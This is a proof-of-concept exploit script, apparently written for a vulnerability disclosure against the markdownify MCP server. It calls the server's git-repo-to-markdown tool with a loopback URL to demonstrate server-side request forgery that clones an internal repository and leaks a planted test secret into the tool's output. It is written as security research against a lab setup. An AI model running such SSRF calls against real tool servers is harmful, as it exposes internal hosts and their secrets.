#!/usr/bin/env bun
/**
 * MARKITDOWNIFY-2026-01 — end-to-end MCP reproduction.
 *
 * Spawns the REAL mcp-markdownify-server (src/index.ts via bun) and invokes the
 * `git-repo-to-markdown` tool over stdio JSON-RPC with a URL pointing at a
 * loopback git-http-backend instance — proving the SSRF reaches internal
 * destinations AND returns cloned repo contents in the tool result.
 *
 * Usage: bun poc/mcp-call.ts [path-to-markdownify-mcp-clone] [repo-url]
 * Exit 0 = tool returned the internal repo's secrets.env contents (VULNERABLE)
 */
import { spawn } from "node:child_process";

const TARGET = process.argv[2] ?? `${process.env.HOME}/ResearchAIRedTeam/markdownify-mcp`;
// argv[3] = tool name, argv[4] = JSON arguments, argv[5] = optional assert-substring
const TOOL = process.argv[3] ?? "git-repo-to-markdown";
const TOOL_ARGS = process.argv[4] ? JSON.parse(process.argv[4]) : { url: "https://127.0.0.1:18443/o/internal.git" };
const NEEDLE = process.argv[5] ?? "INTERNAL-SECRET-12345";
const CALL_TIMEOUT_MS = Number(process.env.MCP_CALL_TIMEOUT_MS ?? 90000);

const server = spawn("bun", ["src/index.ts"], {
  cwd: TARGET,
  env: {
    ...process.env,
    // Only needed because the lab git-http-backend uses a self-signed cert.
    // Real internal Git hosts present certs the host already trusts.
    GIT_SSL_NO_VERIFY: "1",
  },
  stdio: ["pipe", "pipe", "inherit"],
});

let buf = "";
const pending = new Map<number, (v: any) => void>();
let nextId = 1;

server.stdout.on("data", (d) => {
  buf += d.toString();
  let idx;
  while ((idx = buf.indexOf("\n")) >= 0) {
    const line = buf.slice(0, idx).trim();
    buf = buf.slice(idx + 1);
    if (!line) continue;
    try {
      const msg = JSON.parse(line);
      if (msg.id != null && pending.has(msg.id)) {
        pending.get(msg.id)!(msg);
        pending.delete(msg.id);
      }
    } catch { /* non-JSON noise */ }
  }
});

function rpc(method: string, params?: any): Promise<any> {
  const id = nextId++;
  return new Promise((resolve, reject) => {
    pending.set(id, resolve);
    server.stdin.write(JSON.stringify({ jsonrpc: "2.0", id, method, params }) + "\n");
    setTimeout(() => reject(new Error(`timeout waiting for ${method}`)), CALL_TIMEOUT_MS);
  });
}
function notify(method: string, params?: any) {
  server.stdin.write(JSON.stringify({ jsonrpc: "2.0", method, params }) + "\n");
}

const init = await rpc("initialize", {
  protocolVersion: "2024-11-05",
  capabilities: {},
  clientInfo: { name: "poc", version: "0.0.1" },
});
console.log("[*] initialize ->", init.result?.serverInfo ?? init.error);
notify("notifications/initialized");

console.log(`[*] tools/call ${TOOL} args=${JSON.stringify(TOOL_ARGS)}`);
const res = await rpc("tools/call", { name: TOOL, arguments: TOOL_ARGS });

const text: string = (res.result?.content ?? [])
  .map((c: any) => c.text ?? "")
  .join("\n");

console.log("[*] isError:", res.result?.isError ?? res.error);
console.log("[*] output bytes:", text.length);

if (text.includes(NEEDLE)) {
  console.log("[+] VULNERABLE: tool returned internal repo secret:");
  const m = text.match(new RegExp(`[^\\n]*${NEEDLE}[^\\n]*`));
  console.log("    " + (m ? m[0] : NEEDLE));
  server.kill();
  process.exit(0);
} else {
  console.log("[-] needle not found in output");
  console.log(text.slice(0, 2000));
  server.kill();
  process.exit(1);
}
